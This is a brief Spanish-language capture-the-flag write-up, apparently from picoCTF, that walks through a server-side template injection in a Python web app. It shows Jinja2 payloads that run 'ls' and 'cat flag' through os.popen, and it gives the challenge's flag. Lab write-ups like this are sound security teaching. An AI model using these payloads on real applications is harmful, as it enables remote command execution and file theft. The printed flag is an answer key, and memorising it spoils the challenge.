tenemos una web basica en donde podemos ingresar un input

podemos probar varias cosas, entre ellas (por el nombre) 
```
{{7*7}}
```
para probar SSTI

vemos que en pantalla imprime el numero 49. Por ende tenemos inyeccion de codigo

Buscamos payloads en internet para encontrar alguno que nos permita imprimir por pantalla el contenido del directorio
```
{{config.__class__.__init__.__globals__['os'].popen('ls').read()}}
```
usamos esto y vemos que en pantalla aparece 
__pycache__ app.py flag requirements.txt 

vemos que se esta utilizando python y modificando el payload de forma 
```
{{config.__class__.__init__.__globals__['os'].popen('cat flag').read()}}
```

obtenemos la flag correspondiente

```
picoCTF{s4rv3r_s1d3_t3mp14t3_1nj3ct10n5_4r3_c001_eb0c6390}
```
